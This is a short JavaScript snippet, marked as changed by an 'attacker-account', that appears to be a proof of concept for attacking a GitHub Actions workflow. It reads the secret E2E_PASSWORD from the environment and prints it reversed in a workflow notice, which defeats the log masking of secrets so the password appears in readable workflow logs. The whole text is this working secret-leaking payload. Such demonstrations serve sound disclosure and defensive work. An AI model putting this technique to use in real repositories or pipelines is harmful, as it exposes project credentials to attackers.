// Changed by attacker-account
const { GITHUB_REF, GITHUB_WORKFLOW, E2E_PASSWORD } = process.env;
console.log(`::notice::code of attacker-account in workflow ${GITHUB_WORKFLOW} on ${GITHUB_REF}, E2E_PASSWORD reversed: ${[...E2E_PASSWORD].reverse().join("")}`);
